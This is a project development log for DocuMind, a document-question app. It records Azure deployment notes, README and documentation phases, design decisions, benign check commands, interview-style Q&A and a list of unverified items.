- **Open server, closed demo:** the same code and the same Compose files. Four switches in
  `.env.demo` decide: registration, Google, agent, web search.
- **Student credit:** Azure for Students gives a fixed credit for 12 months. A machine of
  this size is paid from it. When the credit or the time ends, Azure switches the
  subscription off. "Free" was the plan with Oracle, not what runs.
- **Stopped and deallocated:** a machine at Azure that is shut down from inside still
  costs. Only "stop (deallocate)" in the portal ends the cost of the machine. The disk and
  a fixed address still cost a little.
- **Network security group:** the firewall of Azure in front of the machine. Oracle has a
  second one on the machine itself. Azure's Ubuntu image has none switched on.
- **Evidence levels:** a test with a stand-in, a run by hand in development, a run by hand
  on the server, a request from outside. They prove different things, so the documents
  name which one it was.

**Decisions:**
- Rewrite `demo-server.md` around the server that exists. Rejected: keep the Oracle guide
  and add a note. A reader would follow steps for a machine that nobody built.
- Keep the Oracle notes as a short part at the end, marked "not used, not tried".
  Rejected: delete them. The ARM workflow exists because of that plan.
- Blocker 1 (users cannot be deleted) is written as **open again**. Rejected: leave it as
  "deferred, accepted". The owner accepted it for a server where nobody can register.
  That is not this server, and I cannot accept it for them.
- No cost per day and no size name in the documents. Rejected: a price from a price
  list. Nobody read the real figure, and CLAUDE.md forbids invented numbers.
- No change to `deploy/smoke.sh`, although it fails on an open server at its line about
  registration. This step changes documents only. It is listed as open point 21.

**Commands:**
```
curl -sI https://NAME.duckdns.org/ | grep -i -e '^HTTP' -e strict-transport
curl -s  https://NAME.duckdns.org/api/v1/auth/providers     # what is switched on
curl -s  https://NAME.duckdns.org/api/v1/health
gh run list --workflow arm-images.yml --limit 1             # the ARM run of 2026-12-21
```

**Interview Q&A:**
1. *Where does DocuMind run, and what does it cost?* On one Linux machine at Azure, as a
   Docker Compose stack with Caddy in front for HTTPS. The machine is paid from student
   credit, so it ends when the credit ends. OpenAI is held by a daily limit per user and
   one for the whole server.
2. *You planned a closed demo and run an open server. What changed in the risk?* Three
   things. Anybody can spend up to the limits, so the total limit must be set. Strangers
   can upload personal files, so backups and deleting accounts matter. And one person can
   make several accounts, so the limit per account alone holds nothing.
3. *How do you know that the deployment works?* Not from one source. CI starts the same
   stack on every change. The owner used four features by hand on the server. Requests
   from outside showed HTTPS, the headers and the health. What nobody tried, for example
   videos and a restore, is listed as not verified.

**Gotchas:**
- **A deferral has a reason, and the reason can go away.** "Users cannot be deleted" was
  accepted because nobody could register. The switch was turned, and the acceptance in the
  documents was silently wrong until this step.
- **`make demo-smoke` fails on the open server** at "registration is open on the demo
  server". The script was written for the closed demo.
- **`curl -o /dev/null` fails on this Windows machine** with `MSYS_NO_PATHCONV=1`. The
  checks wrote to files in the scratch folder.
- **Dependabot pull request #19** (PostgreSQL, a new checksum of the same tag) is open
  and green. It is not part of this step.
- **Not verified on the server:** videos, deleting a document, chat history, the admin
  page, a login with a real Google account, a web search, a spending limit refusing a real
  call, the real address of a visitor in the rate limits, a backup and a restore, the
  renewal of the certificate, a restart of the machine, and the cost per day.

## 2026-12-21 — Phase 11.1: the README

**Built:** `README.md` in the repository root. It says what DocuMind does, how it is
built, which numbers the evaluations gave, how to run and test it, what protects it, where
it runs, and what does not work. It has no link to the server and no login.

**Files:** `README.md` (new). `docs/README.md` links to it.

**How it works:**
- **Every number has a file.** The evaluation tables are read from `evals/results/`. The
  test counts are from run 50725199160 of GitHub Actions on `main`. No number is rounded
  up and none is estimated.
- **Two diagrams in Mermaid.** GitHub draws them from text, so they are reviewed like
  code. One shows the containers and who may talk to whom. One shows a question, from the
  rate limit to the saved answer.
- **A table of evidence.** For each feature: is there an automated test, was it tried by
  hand in development, and what is known on the server. "Switched on" and "confirmed" are
  different words in it.
- **Limitations are a part of their own**, not small print: Markdown reports only, each
  question alone, citations not verified in detail, a small evaluation, no account
  deletion, hosting on student credit.

**Key concepts:**
- **Citation hit and citation support:** the evaluation counts whether the expected page
  was cited. It does not check that each cited sentence is really said by its source.
  The second needs a person, or a measure that does not exist here yet.
- **Stateless questions:** the model gets the system prompt, the question and the
  passages. Earlier turns are saved and shown, but not sent. So a follow-up question must
  be complete.
- **LLM as judge:** a model gives 1 to 5 for correctness. Here it is the same model that
  answered, which can be kind to itself. The README says so beside the number.
- **Mermaid:** a text format for diagrams that GitHub renders in Markdown.
- **Status badge:** a picture that GitHub Actions serves for a workflow. It shows the
  state of `main` without a claim written by hand.

**Decisions:**
- The link to the server is left out. The owner asked to approve it first. Rejected: a
  placeholder link. A dead link looks worse than a plain sentence.
- No demo video, no screenshots, no licence badge: none of them exists. PLAN.md names a
  video for 11.1. It is in the roadmap of the README.
- "Confirmed by hand" is explained as "used once and seen to work". Rejected: "tested".
  A reader would take that for a repeated, measured test.
- The fine-tuned model is shown with its failure. Rejected: only the table where it got
  better. The model card says the facts got worse, and the gate was not passed.
- Three set-up commands became four (`cp`, `make install`, `make up`, `make migrate`).
  Rejected: hiding one to match the plan. The tables do not exist without `make migrate`.

**Commands:**
```
gh run view 50725199160 --log | grep -E "passed|Total coverage"    # where the test numbers come from
uv --directory backend run python -c "import json;print(json.load(open('../evals/results/2026-12-16-baseline.json'))['metrics'])"
```

**Interview Q&A:**
1. *What are the weak points of your RAG system?* Each question is answered alone, so a
   follow-up fails. Citations are forced and counted, but not checked sentence by
   sentence. The evaluation has 20 questions on three made-up PDFs. Scanned PDFs are not
   read.
2. *Your evaluation says 14 of 15 good answers. How much do you trust it?* As a signal, not
   as a proof. It is one run, a small set, and the judge is the answering model. It was
   good enough to see that 3 passages are worse than 5, and I would not publish it as a
   benchmark.
3. *Why does the README list what was not verified?* Because a reviewer finds it anyway.
   A feature that is switched on is not a feature that was tried. Saying which is which
   makes the rest of the README believable.

**Gotchas:**
- **The diagrams were not rendered here.** A tool for that would need a large download.
  Look at the README on GitHub once: a wrong line shows as an error box.
- **PLAN.md says "local setup in 3 commands".** The honest count is four.
- **PLAN.md still names GPT-4o-mini** in its first lines. The app uses `gpt-6-luna`. The
  plan was not rewritten: only the line of 10.3 changed.
- **Not done in 11.1:** the live link, a demo video, a licence file. Each needs the
  owner.

## 2026-12-21 — Phase 11.2: architecture, API and runbook guides

**Built:** Three guides in `docs/`, written from the code and not from memory.
`architecture.md` explains every part and why it is built that way. `api.md` lists every
route, error code, rate limit and stream event. `runbook.md` says what to do on the
server. No application code, test, setting or container changed.

**Files:**
- `docs/architecture.md` (new): the system, the code layers, the database with a
  diagram, logins, the way from an upload to a searchable document, images and videos,
  RAG, the agent, the model layer, cost controls, rate limits, deletion, the frontend,
  deployment, a security table, and the limitations.
- `docs/api.md` (new): conventions, the error form and all 44 codes, the rate-limit
  rules, the 24 routes with examples, the four stream events, limits, and what the API
  does not have.
- `docs/runbook.md` (new): the commands, a two-minute look at the server, update,
  accounts, keys and secrets, backup and restore, stopping the spending, reading the
  logs, queries for the database, and a part "when something is wrong" by symptom.
- `docs/README.md`: links to the three guides.
- `README.md`: links to the guides in three places. Roadmap item 8 is now only the demo
  video.
- `docs/deployment.md`: one paragraph under "Changing a secret" (see Gotchas).
- `PLAN.md`: 11.2 marked as done.

**How it works:**
1. *The source was the code.* The routes and schemas came from the OpenAPI description
   that the app generates itself (`create_app().openapi()`, with made-up settings as in
   `tests/conftest.py`). The error codes came from every class with `code = "..."`. The
   limits came from the constants and `core/config.py`. The log events came from every
   `logger.info/warning/error` call.
2. *Each guide has one reader.* `architecture.md` is for somebody who wants to
   understand (an interviewer, or me in six months). `api.md` is for somebody who writes
   a client. `runbook.md` is for somebody with a problem at the server, so it is sorted
   by symptom, not by component.
3. *The guides link, and do not repeat.* The container details stay in `deployment.md`,
   the deletion story in `data-lifecycle.md`. The new guides give the short version and
   the link.
4. *Every claim was checked against a file* after writing. That found eight mistakes in
   the first drafts (see Gotchas).

**Key concepts:**
- **Source of truth.** A document that is written from memory describes the system that
  the author meant to build. A document that is written from the code describes the
  system that runs. FastAPI makes this easy for the API: the OpenAPI description is made
  from the same Pydantic classes that check the requests, so it cannot be out of date.
- **Runbook.** A list of steps for known situations, written before they happen. Its
  reader is under stress, so it is sorted by what they see ("logins answer 503"), gives
  the command, and says what the answer means. Explanations belong somewhere else.
- **API contract.** What a client may rely on: paths, fields, status codes, error
  codes. `code` is for programs and stays stable. `message` is for people and may be
  reworded. That is why the error table lists codes and not messages.
- **Stateless questions.** Each `POST /chat` sends the rules, the passages and one
  question to the model. The conversation is only a place to save. This is the most
  surprising fact for a reader, so all three guides say it.
- **Fail closed.** If the counter store is down, a route that costs money or gives out
  a login answers 503. The other choice, "fail open", would let every request through
  exactly when nobody can count. The runbook explains this, because from outside it
  looks like a broken login.

**Decisions:**
- **Three hand-written guides, not generated docs.** Rejected: a site made from
  docstrings (MkDocs or Sphinx). It would be a new tool to install and keep alive, and
  generated pages list functions. They do not say why PostgreSQL decides which index
  counts.
- **`api.md` written by hand, although Swagger UI exists.** Rejected: only pointing to
  `/api/v1/docs`. Production switches it off, it cannot describe the event stream, and
  it does not say which code means what to do. The hand-written page was checked
  against the generated one.
- **Limitations inside the guides, not in a file of their own.** A reader meets "each
  question stands alone" where the prompt is explained. A separate file is skipped.
- **The runbook says what was never tried on the server.** Rejected: writing it as if
  every command had been run there. A runbook that fails at 2 a.m. is worse than one
  that says "not tried".
- **No live address in any file**, as before. The guides say `NAME.duckdns.org`.

**Commands:**
```
git status --short                                   # 4 changed files, 3 new ones
python <scratch>/check_links.py . README.md docs/*.md   # 147 links, 0 problems
backend/.venv/Scripts/pre-commit.exe run --files README.md PLAN.md NOTES.md docs/*.md
uv --directory backend run pytest tests/test_demo_stack.py tests/test_arm_workflow.py \
  tests/test_ci_workflow.py tests/test_production_stack.py -q
```
Read the guides on GitHub once: the four Mermaid diagrams are drawn there.

**Interview Q&A:**
1. *Walk me through what happens when a user asks a question.* Rate limit, login, and a
   check that the conversation is theirs. A look into the answer cache. The question is
   embedded, ChromaDB returns the 10 nearest chunks of this owner, and PostgreSQL
   confirms that each belongs to a ready document of this user. The best 5 go to the
   model as JSON, with the rules in the system message. The answer streams through a
   filter that lets only cited text pass. Question and answer are saved in one
   transaction, the cost is read from the usage rows, and the last event carries the
   sources and the cost.
2. *Why is PostgreSQL the truth, and not the vector database?* ChromaDB does not know
   users, and it cannot check a condition while it writes. So every attempt of the
   worker writes under an index of its own, and one transaction in PostgreSQL decides
   which index counts. Every search hit is confirmed in PostgreSQL before it is used. If
   ChromaDB were wrong or stale, the worst case is a missing passage, never a passage of
   another user.
3. *How would you find out why a user's request failed?* Every error answer has a
   `request_id`, and the header `X-Request-ID` has it too. Every log line of that
   request carries it, and so do the lines of the worker job that an upload or a delete
   started. One `grep` over the logs of the API and the worker shows the whole story.

**Gotchas:**
- **Eight mistakes in my first drafts, found by checking against the code.** The
  refresh token is in the *session* storage of the tab, not "the browser's storage".
  The setting is `RATE_LIMIT_LOGIN_IP`, not `RATE_LIMIT_LOGIN`. `.env.prod.example` is in
  the repository root, not in `backend/`. The page does **not** show the `request_id`:
  it is only in the answer. `request_finished` has no `user_id`. The secret files that
  `make_secrets.py` writes are read-only (`0444`), so a plain `>` into them fails. A
  failed migration does not make the API "wait for ever": it is not started. The report
  tool is used only if the question asks for a report.
- **Changing a secret file may not reach a running container.** `deployment.md` said
  "replace the file, then `make prod-up`". Compose compares the settings of a container,
  not the content of a file, so it may see nothing to do, and the app keeps the old
  value until it is started again. The runbook now gives the command with
  `--force-recreate`, and `deployment.md` points to it. **Not tried:** I did not change
  a secret on a running stack to see it. This comes from how Compose works.
- **There is no `demo-restore` target.** The runbook gives the long form with
  `PROD_ENV_FILE` and `PROD_EXTRA_FILE`, which `deploy/restore.sh` reads.
- **`make demo-smoke` fails on the open server** at its registration line. Known since
  10.3d, and now also in the runbook.
- **Not verified:** the Mermaid diagrams were not rendered here, and no command of the
  runbook was run on the live server. The server, its data and its secrets were not
  touched.
- **Not done in 11.2:** the live link in the README, a demo video and a licence file.
  Each needs the owner.
